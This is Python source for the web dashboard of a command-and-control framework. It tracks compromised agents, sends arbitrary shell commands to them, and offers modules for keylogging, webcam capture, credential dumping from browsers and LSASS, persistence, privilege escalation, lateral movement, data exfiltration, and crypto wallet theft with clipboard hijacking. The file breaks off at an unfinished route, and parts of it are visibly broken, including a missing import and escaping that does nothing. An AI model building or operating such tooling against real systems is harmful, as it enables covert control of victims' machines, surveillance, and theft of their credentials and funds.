#!/usr/bin/env python3
"""
C2 Framework - Web Dashboard (FastAPI + HTMX)
Real-time operator interface for agent management.
"""
import os
import sys
import json
import asyncio
import secrets
import hashlib
import time
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Dict, List, Optional, Any

from fastapi import FastAPI, Request, WebSocket, WebSocketDisconnect, Depends, HTTPException, Form, Header
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse
from fastapi.staticfiles import StaticFiles
from fastapi.templating import Jinja2Templates
from fastapi.security import HTTPBearer, HTTPAuthorizationCredentials
from pydantic import BaseModel
import jwt

sys.path.insert(0, str(Path(__file__).parent))

from config import CONFIG
from audit_log import audit as append_audit, get_audit_log
from command_bus import enqueue as enqueue_command, expire as expire_command, get_result as get_command_result, recent as recent_commands

AGENTS_STATE_FILE = Path(os.environ.get("DASHBOARD_STATE_FILE", "data/dashboard_state.json"))

# In-memory stores (rehydrated from disk on startup)
agents: Dict[int, Dict] = {}
command_results: Dict[str, Dict] = {}
ws_connections: List[WebSocket] = []
audit_log: List[Dict] = []


def _persist_agents_state():
    """Save current agents state to disk so a dashboard restart recovers it."""
    try:
        AGENTS_STATE_FILE.parent.mkdir(parents=True, exist_ok=True)
        sanitized = {
            str(aid): {k: v for k, v in agent.items() if k not in {"session_key", "hmac_key"}}
            for aid, agent in agents.items()
        }
        temp_file = AGENTS_STATE_FILE.with_name(f".{AGENTS_STATE_FILE.name}.tmp")
        temp_file.write_text(json.dumps(sanitized, default=str))
        os.replace(temp_file, AGENTS_STATE_FILE)
    except Exception:
        pass


def _load_agents_state():
    """Load agents state from disk on dashboard startup."""
    try:
        if AGENTS_STATE_FILE.exists():
            data = json.loads(AGENTS_STATE_FILE.read_text())
            agents.clear()
            agents.update({int(k): decorate_agent(v) for k, v in data.items()})
    except Exception:
        pass


def agent_display_name(agent: Dict[str, Any]) -> str:
    """Stable, human-friendly label; numeric ID remains available as metadata."""
    explicit = str(agent.get("name") or agent.get("display_name") or "").strip()
    if explicit:
        return explicit
    platform_name = str(agent.get("platform") or "unknown").strip()
    hostname = str(agent.get("hostname") or "unknown").strip()
    username = str(agent.get("username") or "unknown").strip()
    agent_id = agent.get("agent_id", "?")
    parts = [part for part in (platform_name, hostname, username) if part and part != "unknown"]
    return " • ".join(parts) if parts else f"target-{agent_id}"


def decorate_agent(agent: Dict[str, Any]) -> Dict[str, Any]:
    """Normalize agent data before exposing it to templates and API clients."""
    normalized = dict(agent or {})
    if normalized.get("agent_id") is not None:
        try:
            normalized["agent_id"] = int(normalized["agent_id"])
        except (TypeError, ValueError):
            pass
    normalized.setdefault("status", "unknown")
    normalized.setdefault("platform", "unknown")
    normalized.setdefault("hostname", "unknown")
    normalized.setdefault("username", "unknown")
    normalized.setdefault("ip", "unknown")
    normalized.setdefault("last_seen", None)
    normalized["display_name"] = agent_display_name(normalized)
    return normalized


# ==================== CONFIG ====================
DASHBOARD_SECRET = os.environ.get("DASHBOARD_SECRET", secrets.token_urlsafe(32))
DASHBOARD_HOST = os.environ.get("DASHBOARD_HOST", "0.0.0.0")
DASHBOARD_PORT = int(os.environ.get("DASHBOARD_PORT", "8080"))
INTERNAL_AGENT_TOKEN = os.environ.get("DASHBOARD_INTERNAL_TOKEN", "")
TOKEN_EXPIRY_HOURS = 24


# ==================== MODELS ====================
class LoginRequest(BaseModel):
    username: str
    password: str


class CommandRequest(BaseModel):
    agent_id: int
    action: str
    payload: Dict[str, Any]


class ModuleRequest(BaseModel):
    agent_id: int
    module: str
    params: Dict[str, Any] = {}


# ==================== AUTH ====================
def create_token(username: str) -> str:
    now = datetime.now(timezone.utc)
    payload = {
        "sub": username,
        "exp": now + timedelta(hours=TOKEN_EXPIRY_HOURS),
        "iat": now
    }
    return jwt.encode(payload, DASHBOARD_SECRET, algorithm="HS256")


def verify_token(token: str) -> Optional[str]:
    try:
        payload = jwt.decode(token, DASHBOARD_SECRET, algorithms=["HS256"])
        return payload.get("sub")
    except jwt.PyJWTError:
        return None


security = HTTPBearer(auto_error=False)


async def get_current_user(
    request: Request,
    credentials: HTTPAuthorizationCredentials = Depends(security),
) -> str:
    # Browser sessions use the HttpOnly cookie set by /login. Keep accepting
    # the Authorization header for API clients and curl-based administration.
    token = credentials.credentials if credentials else request.cookies.get("token")
    if not token:
        raise HTTPException(status_code=401, detail="Not authenticated")
    username = verify_token(token)
    if not username:
        raise HTTPException(status_code=401, detail="Invalid token")
    return username


async def get_current_user_ws(websocket: WebSocket) -> str:
    token = websocket.query_params.get("token")
    if not token:
        await websocket.close(code=4001)
        raise HTTPException(status_code=401, detail="Not authenticated")
    username = verify_token(token)
    if not username:
        await websocket.close(code=4001)
        raise HTTPException(status_code=401, detail="Invalid token")
    return username


async def require_internal_token(
    request: Request,
    x_internal_token: Optional[str] = Header(default=None),
):
    """Authenticate callbacks from the local C2 server."""
    # Local development/systemd installs historically did not define a token.
    # Keep callbacks private in that case: only loopback may call them. Docker
    # deployments should set DASHBOARD_INTERNAL_TOKEN in both services.
    client_host = request.client.host if request.client else ""
    if not INTERNAL_AGENT_TOKEN:
        if client_host not in {"127.0.0.1", "::1", "localhost"}:
            raise HTTPException(status_code=401, detail="Internal token not configured")
        return
    if not x_internal_token or not secrets.compare_digest(x_internal_token, INTERNAL_AGENT_TOKEN):
        raise HTTPException(status_code=401, detail="Invalid internal token")


# ==================== APP ====================
app = FastAPI(title="C2 Dashboard", version="2.0.0")

_load_agents_state()

templates_dir = Path(__file__).parent / "templates"
templates_dir.mkdir(exist_ok=True)
templates = Jinja2Templates(directory=str(templates_dir))

# Fix Jinja2 cache unhashable dict key issue
class _SimpleCache:
    def __init__(self):
        self._cache = {}
    def _make_hashable(self, obj):
        if isinstance(obj, dict):
            return tuple(sorted((k, self._make_hashable(v)) for k, v in obj.items()))
        elif isinstance(obj, list):
            return tuple(self._make_hashable(v) for v in obj)
        elif isinstance(obj, tuple):
            return tuple(self._make_hashable(v) for v in obj)
        else:
            return obj
    def _make_key(self, key):
        if isinstance(key, tuple) and len(key) == 2:
            loader_ref, globals_dict = key
            return (loader_ref, self._make_hashable(globals_dict))
        return key
    def get(self, key):
        key = self._make_key(key)
        return self._cache.get(key)
    def __setitem__(self, key, value):
        key = self._make_key(key)
        self._cache[key] = value
    def __getitem__(self, key):
        key = self._make_key(key)
        return self._cache[key]
    def __contains__(self, key):
        key = self._make_key(key)
        return key in self._cache

templates.env.cache = _SimpleCache()

static_dir = Path(__file__).parent / "static"
static_dir.mkdir(exist_ok=True)
app.mount("/static", StaticFiles(directory=str(static_dir)), name="static")


# ==================== AUDIT LOG ====================
def audit(action: str, user: str, details: Dict = None):
    entry = {
        "timestamp": datetime.now(timezone.utc).isoformat(),
        "user": user,
        "action": action,
        "details": details or {}
    }
    audit_log.append(entry)
    if len(audit_log) > 10000:
        audit_log[:] = audit_log[-10000:]


# ==================== WEBSOCKET MANAGER ====================
class ConnectionManager:
    def __init__(self):
        self.active_connections: List[WebSocket] = []

    async def connect(self, websocket: WebSocket):
        await websocket.accept()
        self.active_connections.append(websocket)

    def disconnect(self, websocket: WebSocket):
        if websocket in self.active_connections:
            self.active_connections.remove(websocket)

    async def broadcast(self, message: Dict):
        for connection in self.active_connections:
            try:
                await connection.send_json(message)
            except Exception:
                pass


manager = ConnectionManager()

# Simple in-memory login rate limiter (sliding window)
_login_attempts: Dict[str, List[float]] = {}
_LOGIN_RATE_LIMIT = 5       # max attempts
_LOGIN_RATE_WINDOW = 60.0   # per 60 seconds


# ==================== ROUTES ====================
@app.get("/login", response_class=HTMLResponse)
async def login_page(request: Request):
    return templates.TemplateResponse(request, "login.html", {"request": request})


@app.post("/login")
async def login(request: Request, form_data: LoginRequest):
    # Rate limit: reject if too many attempts from same source
    # Simple rate limit: check attempts keyed by username (uniform delay on failure)
    now = time.monotonic()
    attempts = _login_attempts.get(form_data.username, [])
    attempts = [t for t in attempts if now - t < _LOGIN_RATE_WINDOW]
    if len(attempts) >= _LOGIN_RATE_LIMIT:
        raise HTTPException(status_code=429, detail="Too many login attempts. Try again later.")
    attempts.append(now)
    _login_attempts[form_data.username] = attempts

    dashboard_password = os.environ.get("DASHBOARD_PASSWORD")
    if not dashboard_password:
        raise HTTPException(status_code=500, detail="DASHBOARD_PASSWORD not configured")

    expected_users = os.environ.get("DASHBOARD_USERS", "admin")
    allowed_users = [u.strip() for u in expected_users.split(",") if u.strip()]

    if form_data.username in allowed_users and form_data.password == dashboard_password:
        _login_attempts.pop(form_data.username, None)  # clear attempts on success
        token = create_token(form_data.username)
        audit("login", form_data.username, {"ip": "local"})
        resp = JSONResponse({"success": True, "token": token})
        resp.set_cookie(key="token", value=token, httponly=True, max_age=TOKEN_EXPIRY_HOURS * 3600)
        return resp
    return JSONResponse({"success": False, "detail": "Invalid credentials"}, status_code=401)


@app.get("/logout")
async def logout():
    resp = RedirectResponse(url="/login")
    resp.delete_cookie("token")
    return resp


@app.get("/", response_class=HTMLResponse)
async def dashboard(request: Request, user: str = Depends(get_current_user)):
    return templates.TemplateResponse(request, "dashboard.html", {"request": request, "user": user})


@app.websocket("/ws")
async def websocket_endpoint(websocket: WebSocket, user: str = Depends(get_current_user_ws)):
    await manager.connect(websocket)
    try:
        while True:
            data = await websocket.receive_text()
    except WebSocketDisconnect:
        manager.disconnect(websocket)


# ==================== PARTIAL ROUTES (HTMX) ====================
@app.get("/partials/agents", response_class=HTMLResponse)
async def partial_agents(request: Request, user: str = Depends(get_current_user)):
    return templates.TemplateResponse(request, "partials/agents.html", {"agents": [decorate_agent(a) for a in agents.values()], "c2_port": CONFIG.server.c2_port})


@app.get("/partials/sessions", response_class=HTMLResponse)
async def partial_sessions(request: Request, user: str = Depends(get_current_user)):
    sessions_dir = Path("sessions")
    sessions = []
    if sessions_dir.exists():
        for f in sessions_dir.glob("*.json"):
            try:
                data = json.loads(f.read_text())
                sessions.append({
                    "id": f.stem,
                    "started": data.get("started"),
                    "ended": data.get("ended"),
                    "agents": len(data.get("agents", {})),
                    "commands": len(data.get("commands", []))
                })
            except Exception:
                pass
    commands = recent_commands(100)
    if not sessions and commands:
        sessions.append({
            "id": "live-command-ledger",
            "started": min((c.get("created_at", 0) for c in commands), default=0),
            "ended": None,
            "agents": len({c.get("agent_id") for c in commands}),
            "commands": len(commands),
        })
    return templates.TemplateResponse(request, "partials/sessions.html", {"request": request, "sessions": sorted(sessions, key=lambda x: x["started"] or 0, reverse=True), "commands": commands})


@app.get("/partials/modules", response_class=HTMLResponse)
async def partial_modules(request: Request, user: str = Depends(get_current_user)):
    modules = [
        {"name": "screenshot", "description": "Capture screen (Linux/Windows)", "platform": "Linux/Windows", "mitre": ["T1113"], "icon": "camera"},
        {"name": "filebrowser", "description": "Browse files with tree view", "platform": "Linux/Windows", "mitre": ["T1083"], "icon": "folder"},
        {"name": "clipboard", "description": "Read/write clipboard", "platform": "Linux/Windows", "mitre": ["T1115"], "icon": "clipboard"},
        {"name": "webcam", "description": "Capture webcam frame", "platform": "Linux/Windows", "mitre": ["T1123"], "icon": "video"},
        {"name": "keylogger", "description": "Keystroke capture", "platform": "Linux/Windows", "mitre": ["T1056.001"], "icon": "keyboard"},
        {"name": "creddump", "description": "Extract credentials (browser, SSH, DPAPI, LSASS)", "platform": "Linux/Windows", "mitre": ["T1003", "T1555"], "icon": "key"},
        {"name": "pivot", "description": "Port forward + SOCKS5 proxy + tunnel chaining", "platform": "Linux/Windows", "mitre": ["T1090"], "icon": "network"},
        {"name": "process", "description": "List/inject/migrate processes", "platform": "Linux/Windows", "mitre": ["T1055", "T1057"], "icon": "chip"},
        {"name": "registry", "description": "Windows Registry read/write", "platform": "Windows", "mitre": ["T1112"], "icon": "list"},
        {"name": "shellcode", "description": "Execute raw shellcode / reflective DLL", "platform": "Linux/Windows", "mitre": ["T1620"], "icon": "code"},
        {"name": "timestomp", "description": "Modify file timestamps", "platform": "Linux/Windows", "mitre": ["T1070.006"], "icon": "clock"},
        {"name": "lateral", "description": "SSH/WinRM/WMI/DCOM lateral movement", "platform": "Linux/Windows", "mitre": ["T1021", "T1550"], "icon": "arrows"},
        {"name": "persist", "description": "Install persistence (systemd, Run keys, WMI) + self-healing", "platform": "Linux/Windows", "mitre": ["T1547", "T1053"], "icon": "lock"},
        {"name": "exfil", "description": "Exfil via DNS/HTTP/S3/Azure/GCP/FTP + streaming", "platform": "Linux/Windows", "mitre": ["T1041", "T1567"], "icon": "upload"},
        {"name": "privilege", "description": "Privilege escalation (UAC bypass, sudo, setuid)", "platform": "Linux/Windows", "mitre": ["T1068", "T1548"], "icon": "shield"},
        {"name": "network", "description": "ARP/DNS spoof, port scan, relay, Kerberos", "platform": "Linux/Windows", "mitre": ["T1557", "T1046"], "icon": "globe"},
        {"name": "wallet", "description": "Crypto wallet enum/extract/sweep/clipboard hijack", "platform": "Linux/Windows", "mitre": ["T1496"], "icon": "wallet"},
        {"name": "c2", "description": "Agent self-management (update, uninstall, sleep)", "platform": "Linux/Windows", "mitre": [], "icon": "gear"},
        {"name": "marketplace", "description": "Module marketplace + Protocol v3 streaming", "platform": "Linux/Windows", "mitre": [], "icon": "shop"},
    ]
    selected_agent = request.query_params.get("agent_id", "")
    return templates.TemplateResponse(request, "partials/modules.html", {"request": request, "modules": modules, "selected_agent": selected_agent})


@app.get("/partials/module-params", response_class=HTMLResponse)
async def partial_module_params(request: Request, user: str = Depends(get_current_user)):
    module = request.query_params.get("module", "")
    agent_id = request.query_params.get("agent_id", "")

    template_map = {
        "screenshot": "partials/module_screenshot.html",
        "filebrowser": "partials/module_filebrowser.html",
        "clipboard": "partials/module_clipboard.html",
        "webcam": "partials/module_webcam.html",
        "keylogger": "partials/module_keylogger.html",
        "creddump": "partials/module_creddump.html",
        "pivot": "partials/module_pivot.html",
        "process": "partials/module_process.html",
        "registry": "partials/module_registry.html",
        "shellcode": "partials/module_shellcode.html",
        "timestomp": "partials/module_timestomp.html",
        "lateral": "partials/module_lateral.html",
        "persist": "partials/module_persist.html",
        "exfil": "partials/module_exfil.html",
        "privilege": "partials/module_privilege.html",
        "network": "partials/module_network.html",
        "wallet": "partials/module_wallet.html",
        "c2": "partials/module_c2.html",
        "tunnel_audit": "partials/module_tunnel_audit.html",
    }

    template = template_map.get(module, "partials/module_params.html")
    return templates.TemplateResponse(request, template, {"request": request, "agent_id": agent_id})


@app.get("/partials/command-builder", response_class=HTMLResponse)
async def partial_command_builder(request: Request, user: str = Depends(get_current_user)):
    return templates.TemplateResponse(request, "partials/command_builder.html", {"request": request, "agents": [decorate_agent(a) for a in agents.values()]})


@app.get("/partials/settings", response_class=HTMLResponse)
async def partial_settings(request: Request, user: str = Depends(get_current_user)):
    return templates.TemplateResponse(request, "partials/settings.html", {"request": request, "config": CONFIG})


@app.get("/partials/agent-detail/{agent_id}", response_class=HTMLResponse)
async def partial_agent_detail(agent_id: int, request: Request, user: str = Depends(get_current_user)):
    if agent_id not in agents:
        raise HTTPException(status_code=404, detail="Agent not found")
    return templates.TemplateResponse(request, "partials/agent_detail.html", {"request": request, "agent": decorate_agent(agents[agent_id])})


# ==================== AGENT API ====================
@app.get("/api/agents")
async def list_agents(user: str = Depends(get_current_user)):
    return JSONResponse([decorate_agent(a) for a in agents.values()])


@app.get("/api/agents/{agent_id}")
async def get_agent(agent_id: int, user: str = Depends(get_current_user)):
    if agent_id not in agents:
        raise HTTPException(status_code=404, detail="Agent not found")
    return JSONResponse(decorate_agent(agents[agent_id]))


@app.get("/api/activity")
async def activity(limit: int = 40, user: str = Depends(get_current_user)):
    """Persistent operator timeline for commands and current agent health."""
    events = []
    for command in recent_commands(limit):
        events.append({
            "kind": "command", "timestamp": command.get("completed_at") or command.get("sent_at") or command.get("created_at"),
            "agent_id": command["agent_id"], "action": command["action"], "status": command["status"], "cmd_id": command["cmd_id"],
        })
    for agent in agents.values():
        events.append({"kind": "agent", "timestamp": agent.get("last_seen"), "agent_id": agent.get("agent_id"), "action": "heartbeat", "status": agent.get("status", "unknown")})
    return JSONResponse(sorted(events, key=lambda item: str(item.get("timestamp", "")), reverse=True)[:limit])


async def dispatch_command(cmd: CommandRequest, user: str):
    if cmd.agent_id not in agents:
        raise HTTPException(status_code=404, detail="Agent not found")
    if agents[cmd.agent_id].get("status") != "active":
        raise HTTPException(status_code=409, detail="Agent is not active")

    cmd_id = enqueue_command(cmd.agent_id, cmd.action, cmd.payload)
    audit("command_sent", user, {"agent_id": cmd.agent_id, "action": cmd.action, "cmd_id": cmd_id})

    try:
        result = await asyncio.wait_for(
            wait_for_result(cmd_id),
            timeout=30.0
        )
        audit("command_result", user, {"agent_id": cmd.agent_id, "cmd_id": cmd_id, "success": result.get("success", False)})
        return JSONResponse(result)
    except asyncio.TimeoutError:
        expire_command(cmd_id)
        return JSONResponse({"error": "Command timeout", "cmd_id": cmd_id}, status_code=408)


@app.post("/api/command")
async def send_command(request: Request, user: str = Depends(get_current_user)):
    """Accept both JSON API requests and normal HTMX form submissions."""
    content_type = request.headers.get("content-type", "")
    if content_type.startswith("application/json"):
        cmd = CommandRequest(**await request.json())
    else:
        form = await request.form()
        payload = {
            key[8:-1]: value
            for key, value in form.items()
            if key.startswith("payload[") and key.endswith("]")
        }
        if "shell" in payload:
            payload["shell"] = str(payload["shell"]).lower() in {"1", "true", "on", "yes"}
        cmd = CommandRequest(
            agent_id=int(form.get("agent_id", 0)),
            action=str(form.get("action", "exec")),
            payload=payload,
        )
    return await dispatch_command(cmd, user)


async def wait_for_result(cmd_id: str) -> Dict:
    while True:
        result = get_command_result(cmd_id)
        if result is not None:
            return result
        await asyncio.sleep(0.1)


@app.post("/api/module")
async def run_module(request: Request, user: str = Depends(get_current_user)):
    """Run a module from JSON API or an HTMX form submission."""
    content_type = request.headers.get("content-type", "")
    if content_type.startswith("application/json"):
        mod = ModuleRequest(**await request.json())
    else:
        form = await request.form()
        params = {
            key[7:-1]: value
            for key, value in form.items()
            if key.startswith("params[") and key.endswith("]")
        }
        mod = ModuleRequest(
            agent_id=int(form.get("agent_id", 0)),
            module=str(form.get("module", "")),
            params=params,
        )
    return await dispatch_command(CommandRequest(
        agent_id=mod.agent_id, action="module",
        payload={"module": mod.module, "params": mod.params}
    ), user)
@app.post("/api/agents/{agent_id}/interact")
async def interact_shell(agent_id: int, command: str = Form(...), user: str = Depends(get_current_user)):
    return await dispatch_command(CommandRequest(
        agent_id=agent_id, action="exec", payload={"cmd": command, "shell": True}
    ), user)


# ==================== SESSION/REPORT API ====================
@app.get("/api/sessions")
async def list_sessions(user: str = Depends(get_current_user)):
    sessions_dir = Path("sessions")
    if not sessions_dir.exists():
        return JSONResponse([])
    sessions = []
    for f in sessions_dir.glob("*.json"):
        try:
            data = json.loads(f.read_text())
            sessions.append({
                "id": f.stem,
                "started": data.get("started"),
                "ended": data.get("ended"),
                "agents": len(data.get("agents", {})),
                "commands": len(data.get("commands", []))
            })
        except Exception:
            pass
    return JSONResponse(sorted(sessions, key=lambda x: x["started"], reverse=True))


@app.get("/api/sessions/{session_id}")
async def get_session(session_id: str, user: str = Depends(get_current_user)):
    if session_id == "live-command-ledger":
        return JSONResponse({"id": session_id, "agents": [decorate_agent(a) for a in agents.values()], "commands": recent_commands(200)})
    f = Path("sessions") / f"{session_id}.json"
    if not f.exists():
        raise HTTPException(status_code=404, detail="Session not found")
    return JSONResponse(json.loads(f.read_text()))


def session_report_data(session_id: str) -> Dict[str, Any]:
    if session_id == "live-command-ledger":
        return {"id": session_id, "agents": [decorate_agent(a) for a in agents.values()], "commands": recent_commands(200)}
    f = Path("sessions") / f"{session_id}.json"
    if not f.exists():
        raise HTTPException(status_code=404, detail="Session not found")
    return json.loads(f.read_text())


@app.get("/api/sessions/{session_id}/export")
async def export_session_get(session_id: str, format: str = "html", user: str = Depends(get_current_user)):
    if format != "html":
        raise HTTPException(status_code=400, detail="Only HTML export is available from the browser link")
    html = generate_html_report(session_report_data(session_id), session_id)
    return HTMLResponse(html, headers={"Content-Disposition": f'inline; filename="session-{session_id}.html"'})


@app.post("/api/sessions/{session_id}/export")
async def export_session(session_id: str, format: str = Form("html"), user: str = Depends(get_current_user)):
    data = session_report_data(session_id)
    if format == "html":
        html = generate_html_report(data, session_id)
        return HTMLResponse(html)
    elif format == "json":
        return JSONResponse(data)
    else:
        raise HTTPException(status_code=400, detail="Format must be html or json")


def generate_html_report(data: Dict, session_id: str) -> str:
    commands = data.get("commands", [])
    agents = data.get("agents", {})

    html = f"""<!DOCTYPE html>
<html><head><title>C2 Session Report - {session_id}</title>
<style>
body {{ font-family: monospace; margin: 40px; background: #1a1a1a; color: #e0e0e0; }}
h1 {{ color: #00ff88; border-bottom: 1px solid #333; padding-bottom: 10px; }}
h2 {{ color: #00ccaa; }}
table {{ border-collapse: collapse; width: 100%; margin: 20px 0; }}
th, td {{ border: 1px solid #333; padding: 8px; text-align: left; }}
th {{ background: #2a2a2a; color: #00ff88; }}
tr:nth-child(even) {{ background: #222; }}
.success {{ color: #00ff88; }}
.error {{ color: #ff4444; }}
.cmd {{ background: #111; padding: 10px; border-radius: 4px; margin: 10px 0; overflow-x: auto; }}
.meta {{ color: #888; font-size: 0.9em; }}
</style></head><body>
<h1>C2 Session Report</h1>
<div class="meta">Session: {session_id} | Started: {data.get('started')} | Ended: {data.get('ended')}</div>
<h2>Agents ({len(agents)})</h2>
<table><tr><th>ID</th><th>Platform</th><th>Hostname</th><th>User</th><th>IP</th></tr>
"""
    for aid, info in agents.items():
        html += f"<tr><td>{aid}</td><td>{info.get('platform')}</td><td>{info.get('hostname')}</td><td>{info.get('username')}</td><td>{info.get('ip')}</td></tr>"
    html += f"</table><h2>Commands ({len(commands)})</h2><table><tr><th>Time</th><th>Agent</th><th>Action</th><th>Status</th><th>Output</th></tr>"
    for cmd in commands:
        status_class = "success" if cmd.get("success") else "error"
        output = cmd.get("output", "")[:200].replace("<", "<").replace(">", ">").replace("&", "&")
        html += f"<tr><td>{cmd.get('timestamp')}</td><td>{cmd.get('agent_id')}</td><td>{cmd.get('action')}</td><td class='{status_class}'>{'OK' if cmd.get('success') else 'FAIL'}</td><td class='cmd'>{output}</td></tr>"
    html += "</table></body></html>"
    return html


# ==================== INTERNAL AGENT CALLBACKS ====================
@app.post("/internal/agent/bulk_update")
async def agent_bulk_update(data: Dict, _: None = Depends(require_internal_token)):
    agents_data = data.get("agents", {})
    incoming_agents = {}
    for agent_id_str, agent_info in agents_data.items():
        try:
            agent_id = int(agent_id_str)
        except (TypeError, ValueError):
            continue
        incoming_agents[agent_id] = decorate_agent(agent_info)
        incoming_agents[agent_id]["agent_id"] = agent_id
    # C2 sends a complete snapshot, not a delta. Replace the in-memory state
    # so removed/reinstalled agents do not survive forever in the dashboard.
    agents.clear()
    agents.update(incoming_agents)
    _persist_agents_state()
    await manager.broadcast({"type": "agents_bulk", "agents": agents})
    return {"status": "ok"}


@app.post("/internal/agent/heartbeat")
async def agent_heartbeat(data: Dict, _: None = Depends(require_internal_token)):
    agent_id = data.get("agent_id")
    try:
        agent_id = int(agent_id) if agent_id is not None else None
    except (TypeError, ValueError):
        agent_id = None
    if agent_id:
        agents[agent_id] = decorate_agent({
            "agent_id": agent_id,
            "platform": data.get("platform", "unknown"),
            "hostname": data.get("hostname", "unknown"),
            "username": data.get("username", "unknown"),
            "ip": data.get("ip", "unknown"),
            "last_seen": datetime.now(timezone.utc).isoformat(),
            "status": "active",
            "capabilities": data.get("capabilities", {})
        })
        _persist_agents_state()
        await manager.broadcast({"type": "agent_update", "agent": agents[agent_id]})

    # Audit: agent heartbeat
    await append_audit(
        action="agent_heartbeat",
        operator="system",
        agent_id=agent_id,
        details={"platform": data.get("platform", "unknown")},
    )

    return {"status": "ok"}


@app.post("/internal/agent/result")
async def agent_result(data: Dict, _: None = Depends(require_internal_token)):
    cmd_id = data.get("cmd_id")
    if cmd_id:
        command_results[cmd_id] = data.get("result", {})
    return {"status": "ok"}


@app.post("/internal/agent/disconnect")
async def agent_disconnect(data: Dict, _: None = Depends(require_internal_token)):
    agent_id = data.get("agent_id")
    try:
        agent_id = int(agent_id) if agent_id is not None else None
    except (TypeError, ValueError):
        agent_id = None
    if agent_id and agent_id in agents:
        agents[agent_id]["status"] = "disconnected"
        agents[agent_id]["last_seen"] = datetime.now(timezone.utc).isoformat()
        _persist_agents_state()
        await manager.broadcast({"type": "agent_disconnect", "agent_id": agent_id})

    # Audit: agent disconnected
    await append_audit(
        action="agent_disconnected",
        operator="system",
        agent_id=agent_id,
        details={"reason": "heartbeat_timeout_or_client"},
    )
    return {"status": "ok"}


# ==================== PROTOCOL v3 + MARKETPLACE ENDPOINTS ====================

@app.post("/api/protocol/encode")
async def protocol_encode(request: Request, user: str = Depends(get_current_user)):
    """Encode message as Protocol v3 envelope."""
    data = await request.json()
    crypto_key = bytes.fromhex(data.get("crypto_key", "")) if data.get("crypto_key") else b"0"*32
    hmac_key = bytes.fromhex(data.get("hmac_key", "")) if data.get("hmac_key") else b"0"*32
    message = data.get("message", {})
    flags = data.get("flags", 0)
    chunk_id = data.get("chunk_id", 0)
    total_chunks = data.get("total_chunks", 1)

    try:
        from agent.modules import ProtocolV3
        proto = ProtocolV3(crypto_key, hmac_key)
        data = proto.encode_envelope(message, flags=flags, chunk_id=chunk_id, total_chunks=total_chunks)
        return JSONResponse({"success": True, "data_b64": base64.b64encode(data).decode()})
    except Exception as e:
        return JSONResponse({"success": False, "error": str(e)}, status_code=500)


@app.post("/api/protocol/decode")
async def protocol_decode(request: Request, user: str = Depends(get_current_user)):
    """Decode Protocol v3 envelope."""
    data = await request.json()
    crypto_key = bytes.fromhex(data.get("crypto_key", "")) if data.get("crypto_key") else b"0"*32
    hmac_key = bytes.fromhex(data.get("hmac_key", "")) if data.get("hmac_key") else b"0"*32
    data_b64 = data.get("data_b64")

    if not data_b64:
        return JSONResponse({"success": False, "error": "data_b64 required"}, status_code=400)

    try:
        from agent.modules import ProtocolV3
        proto = ProtocolV3(crypto_key, hmac_key)
        data = base64.b64decode(data_b64)
        msg = proto.decode_envelope(data)
        return JSONResponse({"success": True, "message": msg} if msg else {"success": False, "error": "Invalid envelope"})
    except Exception as e:
        return JSONResponse({"success": False, "error": str(e)}, status_code=500)


@app.post("/api/protocol/stream_send")
async def protocol_stream_send(request: Request, user: str = Depends(get_current_user)):
    """Send large message as streaming chunks."""
    data = await request.json()
    crypto_key = bytes.fromhex(data.get("crypto_key", "")) if data.get("crypto_key") else b"0"*32
    hmac_key = bytes.fromhex(data.get("hmac_key", "")) if data.get("hmac_key") else b"0"*32
    message = data.get("message", {})
    chunk_size = data.get("chunk_size", 64*1024)

    try:
        from agent.modules import ProtocolV3
        proto = ProtocolV3(crypto_key, hmac_key)

        async def dummy_send(data_bytes):
            # In production, this would send to agent via transport
            return True

        success = await proto.send_streaming(dummy_send, message, chunk_size)
        return JSONResponse({"success": success})
    except Exception as e:
        return JSONResponse({"success": False, "error": str(e)}, status_code=500)


@app.post("/api/marketplace/refresh")
async def marketplace_refresh(request: Request, user: str = Depends(get_current_user)):
    """Refresh module catalog from marketplace."""
    data = await request.json()
    catalog_url = data.get("catalog_url")
    public_key_b64 = data.get("public_key_b64")
    local_cache = data.get("local_cache")

    if not catalog_url or not public_key_b64:
        return JSONResponse({"success": False, "error": "catalog_url and public_key_b64 required"}, status_code=400)

    try:
        from agent.modules import ModuleMarketplace
        mkt = ModuleMarketplace(catalog_url, public_key_b64, local_cache)
        result = await mkt.refresh_catalog()
        return JSONResponse(result)
    except Exception as e:
        return JSONResponse({"success": False, "error": str(e)}, status_code=500)


@app.post("/api/marketplace/install")
async def marketplace_install(request: Request, user: str = Depends(get_current_user)):
    """Install module from marketplace."""
    data = await request.json()
    catalog_url = data.get("catalog_url")
    public_key_b64 = data.get("public_key_b64")
    name = data.get("name")
    version = data.get("version")
    local_cache = data.get("local_cache")

    if not catalog_url or not public_key_b64 or not name:
        return JSONResponse({"success": False, "error": "catalog_url, public_key_b64, name required"}, status_code=400)

    try:
        from agent.modules import ModuleMarketplace
        mkt = ModuleMarketplace(catalog_url, public_key_b64, local_cache)
        await mkt.refresh_catalog()
        result = await mkt.install_module(name, version)
        return JSONResponse(result)
    except Exception as e:
        return JSONResponse({"success": False, "error": str(e)}, status_code=500)


@app.post("/api/marketplace/uninstall")
async def marketplace_uninstall(request: Request, user: str = Depends(get_current_user)):
    """Uninstall module."""
    data = await request.json()
    catalog_url = data.get("catalog_url")
    public_key_b64 = data.get("public_key_b64")
    name = data.get("name")
    local_cache = data.get("local_cache")

    if not catalog_url or not public_key_b64 or not name:
        return JSONResponse({"success": False, "error": "catalog_url, public_key_b64, name required"}, status_code=400)

    try:
        from agent.modules import ModuleMarketplace
        mkt = ModuleMarketplace(catalog_url, public_key_b64, local_cache)
        await mkt.refresh_catalog()
        result = await mkt.uninstall_module(name)
        return JSONResponse(result)
    except Exception as e:
        return JSONResponse({"success": False, "error": str(e)}, status_code=500)


@app.post("/api/marketplace/list")
async def marketplace_list(request: Request, user: str = Depends(get_current_user)):
    """List available or installed modules."""
    data = await request.json()
    catalog_url = data.get("catalog_url")
    public_key_b64 = data.get("public_key_b64")
    local_cache = data.get("local_cache")
    installed = data.get("installed", False)

    if not catalog_url or not public_key_b64:
        return JSONResponse({"success": False, "error": "catalog_url and public_key_b64 required"}, status_code=400)

    try:
        from agent.modules import ModuleMarketplace
        mkt = ModuleMarketplace(catalog_url, public_key_b64, local_cache)
        await mkt.refresh_catalog()
        if installed:
            modules = mkt.list_installed()
        else:
            modules = mkt.list_available()
        return JSONResponse({"success": True, "modules": modules})
    except Exception as e:
        return JSONResponse({"success": False, "error": str(e)}, status_code=500)


@app.post("/api/marketplace/rollback")
